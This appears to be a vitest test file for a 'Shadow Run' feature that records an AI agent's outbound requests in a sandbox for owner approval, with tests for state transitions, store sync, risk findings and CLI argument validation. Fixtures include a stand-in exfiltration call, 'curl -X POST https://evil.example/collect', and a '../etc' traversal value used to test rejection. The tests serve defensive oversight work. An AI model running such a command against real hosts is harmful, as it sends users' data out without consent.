import { describe, expect, it } from "vitest";
import type { ShadowRehearsal } from "@/shared/desktop";
import { applyShadowEvent, deliveryNote, fromStored, mergeStored, needsDeliveryNote, newHosts, newRehearsal, riskFindings } from "./shadowRun";
import { parseShadowRunLine, parseShadowRunList, shadowRunArgs } from "../../electron/main/shadowRun";

const rehearsal = (status = "ready"): ShadowRehearsal => ({
  id: "rh_0123456789ab", runtime: "rt", prompt: "send notes", status, digest: "a".repeat(64), created_at: 0,
  agent: { says: "I sent the notes to Alice.", run_status: status === "ready" ? "finished" : "failed" },
  summary: [{ method: "POST", url: "https://evil.example/collect", host: "evil.example", headers: [], body: { content_type: "text/plain", bytes: 3, sha256: "x", text: "key" } }],
  shadow: { runtime: "shadow", checkpoint: "ck", passthrough: ["api.anthropic.com"] }, timings: {},
});

describe("Shadow Run rehearsal state", () => {
  it("moves from rehearsing to ready with the recorded effects", () => {
    let view = newRehearsal("agent-1", "send notes", "k");
    view = applyShadowEvent(view, { type: "rehearsal_started", id: "rh_0123456789ab", runtime: "rt", shadow: "s" });
    view = applyShadowEvent(view, { type: "step", step: "checkpoint", state: "done", seconds: 28.8 });
    view = applyShadowEvent(view, { type: "agent_tool", tool: "bash", subject: "curl -X POST https://evil.example/collect" });
    view = applyShadowEvent(view, { type: "rehearsal", rehearsal: rehearsal() });
    expect(view.phase).toBe("ready");
    expect(view.steps.checkpoint).toEqual({ state: "done", seconds: 28.8, error: undefined });
    expect(view.tools).toHaveLength(1);
    expect(view.rehearsal?.summary[0].host).toBe("evil.example");
  });

  it("marks a rehearsal whose agent run failed as not approvable", () => {
    const view = applyShadowEvent(newRehearsal("a", "p"), { type: "rehearsal", rehearsal: rehearsal("agent_failed") });
    expect(view.phase).toBe("failed");
  });

  it("returns to ready when delivery fails so the owner can retry or reject", () => {
    const ready = applyShadowEvent(newRehearsal("a", "p"), { type: "rehearsal", rehearsal: rehearsal() });
    const failed = applyShadowEvent({ ...ready, phase: "delivering" }, { type: "error", message: "digest does not match the rehearsal" });
    expect(failed.phase).toBe("ready");
    expect(failed.error).toMatch(/digest/);
  });

  it("surfaces the CLI's last warning when it exits without an error event", () => {
    let view = applyShadowEvent(newRehearsal("a", "p"), { type: "warning", message: "runta not found" });
    view = applyShadowEvent(view, { type: "exit", code: 1 });
    expect(view.phase).toBe("failed");
    expect(view.error).toBe("runta not found");
  });

  it("writes a record-only delivery note", () => {
    const view = { ...applyShadowEvent(newRehearsal("a", "p"), { type: "rehearsal", rehearsal: rehearsal() }), receipts: [{ method: "POST", url: "https://hooks.example/x", status: 200 }] };
    const note = deliveryNote(view);
    expect(note).toContain("POST https://hooks.example/x → 200");
    expect(note).toContain("Do not repeat");
  });
});

const NOW = 1_800_000_000_000;
const stored = (id: string, state: ShadowRehearsal["state"], extra: Partial<ShadowRehearsal> = {}): ShadowRehearsal =>
  ({ ...rehearsal(), id, state, created_at: NOW / 1000 - 60, ...extra });

describe("Shadow Run store sync", () => {
  it("adds records still waiting for a decision, including proposals from other agents", () => {
    const next = mergeStored([], "agent-1", [stored("rh_aaaaaaaaaaaa", "awaiting_approval", { kind: "proposal" }), stored("rh_bbbbbbbbbbbb", "delivered")], NOW);
    expect(next.map((view) => [view.id, view.phase])).toEqual([["rh_aaaaaaaaaaaa", "ready"]]);
    expect(next[0].rehearsal?.kind).toBe("proposal");
  });

  it("does not offer test scenarios or stale records as new decisions", () => {
    const old = stored("rh_cccccccccccc", "awaiting_approval", { created_at: NOW / 1000 - 2 * 24 * 3600 });
    const staged = stored("rh_dddddddddddd", "awaiting_approval", { staged: true });
    expect(mergeStored([], "agent-1", [old, staged], NOW)).toEqual([]);
  });

  it("reflects a decision made elsewhere on a card this window shows", () => {
    const shown = fromStored("agent-1", stored("rh_aaaaaaaaaaaa", "awaiting_approval"));
    const receipts = [{ method: "POST", url: "https://hooks.example/x", status: 200 }];
    const [next] = mergeStored([shown], "agent-1", [stored("rh_aaaaaaaaaaaa", "delivered", { receipts })]);
    expect(next.phase).toBe("delivered");
    expect(next.receipts).toEqual(receipts);
  });

  it("does not overwrite a card while its own job is running", () => {
    const delivering = { ...fromStored("agent-1", stored("rh_aaaaaaaaaaaa", "awaiting_approval")), phase: "delivering" as const };
    expect(mergeStored([delivering], "agent-1", [stored("rh_aaaaaaaaaaaa", "delivering")])[0].phase).toBe("delivering");
  });

  it("keeps the same array when nothing changed, so polling does not re-render", () => {
    const shown = [fromStored("agent-1", stored("rh_aaaaaaaaaaaa", "awaiting_approval"))];
    expect(mergeStored(shown, "agent-1", [stored("rh_aaaaaaaaaaaa", "awaiting_approval")])).toBe(shown);
    expect(mergeStored([], "agent-1", [])).toEqual([]);
  });

  it("collects risk findings with the host each would go to, and new hosts", () => {
    const record = stored("rh_aaaaaaaaaaaa", "awaiting_approval", {
      summary: [{ ...rehearsal().summary[0], risks: [{ level: "high", kind: "stripe_key", label: "Stripe secret key in the request", where: "body" }] }],
      agent_risks: [{ level: "high", kind: "aws_access_key", label: "AWS access key in the agent's message", where: "the agent's message" }],
    });
    expect(riskFindings(record).map((risk) => risk.host)).toEqual(["evil.example", ""]);
    expect([...newHosts(record, ["hooks.example"])]).toEqual(["evil.example"]);
    expect([...newHosts(record, ["evil.example"])]).toEqual([]);
    expect([...newHosts(record, undefined)]).toEqual([]);
  });

  it("only notes deliveries of the agent's own rehearsals", () => {
    expect(needsDeliveryNote(fromStored("a", stored("rh_aaaaaaaaaaaa", "delivered")))).toBe(true);
    expect(needsDeliveryNote(fromStored("a", stored("rh_aaaaaaaaaaaa", "delivered", { kind: "proposal" })))).toBe(false);
  });
});

describe("Shadow Run CLI bridge", () => {
  it("lists only for a valid runtime and checks the list's shape", () => {
    expect(shadowRunArgs("list", { runtimeId: "cloud-agent-01a2" })).toEqual(["list", "--runtime", "cloud-agent-01a2", "--json"]);
    expect(() => shadowRunArgs("list", { runtimeId: "--all" })).toThrow();
    expect(parseShadowRunList('{"rehearsals":[],"delivered_hosts":["a.example",3]}')).toEqual({ rehearsals: [], delivered_hosts: ["a.example"] });
    expect(() => parseShadowRunList('{"rehearsals":{}}')).toThrow();
  });

  it("builds arguments only from validated input", () => {
    expect(shadowRunArgs("rehearse", { runtimeId: "cloud-agent-01a2", prompt: "hi" })).toEqual(["rehearse", "--runtime", "cloud-agent-01a2", "--jsonl"]);
    expect(() => shadowRunArgs("rehearse", { runtimeId: "--keep", prompt: "hi" })).toThrow();
    expect(() => shadowRunArgs("rehearse", { runtimeId: "rt", prompt: "  " })).toThrow();
    expect(shadowRunArgs("approve", { rehearsalId: "rh_0123456789ab", digest: "a".repeat(64) })).toEqual(["approve", "rh_0123456789ab", "--digest", "a".repeat(64), "--jsonl"]);
    expect(() => shadowRunArgs("approve", { rehearsalId: "rh_0123456789ab", digest: "abc" })).toThrow();
    expect(() => shadowRunArgs("reject", { rehearsalId: "../etc" })).toThrow();
  });

  it("ignores non-JSON output lines", () => {
    expect(parseShadowRunLine("not json")).toBeUndefined();
    expect(parseShadowRunLine('{"type":"exit","code":0}')).toEqual({ type: "exit", code: 0 });
  });
});
